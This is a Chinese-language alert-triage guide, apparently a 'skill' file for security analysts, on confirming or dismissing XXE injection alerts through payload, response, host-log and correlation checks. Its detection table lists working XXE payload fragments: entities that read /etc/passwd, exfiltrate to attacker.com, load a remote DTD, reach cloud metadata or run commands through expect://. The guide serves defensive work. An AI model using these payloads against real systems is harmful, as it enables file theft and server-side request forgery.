# XXE XML 外部实体注入告警研判 Skill

## D1 - 环境匹配度

### 需确认项
- **XML 处理**：是否接受 XML 输入（SOAP 接口、XML 上传、Office 文件解析）
- **解析器配置**：XML 解析器是否禁用了外部实体（DTD）
- **语言/框架**：Java（SAX/DOM）、PHP（libxml）、Python（lxml/etree）、.NET

### 匹配判定
| 载荷特征 | 目标环境 | 判定 |
|----------|---------|------|
| `<!DOCTYPE>` + `<!ENTITY>` | 接受 XML 输入的接口 | ✅ 匹配 |
| SOAP 请求中的 XXE | SOAP Web Service | ✅ 匹配 |
| Office 文件中嵌入 XXE | 解析 docx/xlsx 的服务 | ✅ 匹配 |
| XXE 载荷 → 接口仅接受 JSON | 不匹配 | ❌ 无效攻击 |

---

## D2 - 流量载荷分析

### 关键特征

| 特征 | 攻击意图 |
|------|---------|
| `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` | 读取本地文件 |
| `<!ENTITY xxe SYSTEM "http://attacker.com/steal">` | 外带数据到攻击者服务器 |
| `<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">` | 远程 DTD 加载（参数实体） |
| `<!ENTITY xxe SYSTEM "file:///proc/self/environ">` | 读取进程环境变量 |
| `<!ENTITY xxe SYSTEM "http://169.254.169.254/">` | SSRF + XXE 组合读取云元数据 |
| `<!ENTITY xxe SYSTEM "expect://id">` | PHP expect 协议执行命令 |
| `<!ENTITY xxe SYSTEM "gopher://...">` | Gopher 协议攻击内网 |
| CDATA 包裹 + 参数实体 | 绕过内容过滤读取含特殊字符的文件 |

### 载荷位置
- **HTTP Body**：XML 格式的请求体
- **SOAP 请求**：SOAP Envelope 中
- **文件上传**：SVG、docx、xlsx（本质为 XML）

---

## D3 - 响应特征分析

### 攻击成功特征
| 指标 | 表现 |
|------|------|
| 状态码 | `200 OK` |
| 响应内容 | 实体引用位置出现文件内容（`root:x:0:0:`） |
| OOB 外带 | 攻击者服务器收到带数据的 HTTP 请求 |
| DNS | 目标解析了攻击者控制的域名 |

### 攻击失败特征
| 指标 | 表现 |
|------|------|
| 状态码 | `400`/`500` |
| 响应内容 | XML 解析错误、`DOCTYPE is disallowed` |

### WAF 拦截特征
| 指标 | 表现 |
|------|------|
| 状态码 | `403` |
| 响应内容 | `DOCTYPE not allowed` / WAF 拦截页 |

> **核心判定**：响应中的实体引用位置出现系统文件内容 → **确认 XXE 利用成功**。

---

## D4 - 业务误报排除

### 常见误报场景

1. **SOAP 接口的正常 XML 请求**
   - 特征：业务系统间的正常 SOAP 调用，XML 中含 DTD 声明
   - 区分：DTD 中无 `SYSTEM` 关键字，或引用的是内部已知 DTD 文件

2. **Office 文件上传处理**
   - 特征：用户上传的 docx 文件中含标准 XML DTD
   - 区分：Office 文件中的 DTD 为标准 OOXML 声明，无 `SYSTEM` 外部引用

3. **XML 配置文件导入**
   - 特征：管理员导入应用配置 XML 文件
   - 区分：来源为管理后台，导入内容为标准配置格式

---

## D5 - 主机侧联动校验

### 必查项目

| 检查点 | 命令/位置 | 异常表现 |
|--------|----------|---------|
| 网络连接 | `netstat -antp` | 应用进程外联到攻击者服务器（外带数据） |
| DNS 日志 | DNS 查询日志 | 解析了攻击者控制的域名 |
| 文件访问 | `auditd` 日志 / `strace` | 应用进程读取了 `/etc/passwd` 等敏感文件 |
| 应用日志 | XML 解析器日志 | DTD 处理报错或加载外部资源记录 |
| 出站流量 | 抓包 / 流量日志 | HTTP 请求中包含敏感文件内容 |

---

## D6 - 时空关联分析

### 横向关联
- 同源 IP 是否尝试多个接受 XML 的接口
- 是否伴随 SSRF（XXE → SSRF 是常见攻击链）

### 纵向关联
- 目标服务在前后 1 小时内是否出现：
  - SSRF 告警（XXE 利用 SSRF）
  - 敏感文件泄露告警
  - 异常外联告警

### 判定权重

| 关联组合 | 定性 |
|---------|------|
| D3 响应含文件内容 / OOB 外带成功 | **真告警 - 信息泄露** |
| D2 载荷含 SSRF 特征 + D5 发现外联 | **真告警 - SSRF 利用** |
| D2 载荷危险 + D3 解析器报错（XXE 被禁） | **真告警 - 已拦截** |
| D4 确认为正常 SOAP/XML 业务 | **误报 - 关闭** |
